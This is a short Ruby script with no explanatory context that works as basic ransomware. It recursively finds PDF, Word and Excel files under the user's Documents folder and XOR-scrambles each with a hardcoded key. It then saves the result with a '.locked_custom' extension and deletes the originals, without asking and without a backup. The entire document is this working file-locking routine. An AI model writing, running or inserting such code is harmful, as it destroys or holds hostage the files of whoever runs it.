#!/usr/bin/env ruby
key = [0x4a, 0x91, 0x33, 0xe2]
Dir.glob(File.expand_path('~/Documents/**/*.{pdf,docx,xlsx}')).each do |f|
  raw = File.binread(f).bytes
  out = raw.each_with_index.map { |b, i| (b ^ key[i % 4]).chr }.join
  File.binwrite(f + '.vaulted', out)
  File.rename(f + '.vaulted', f + '.locked_custom')
  File.delete(f)
end
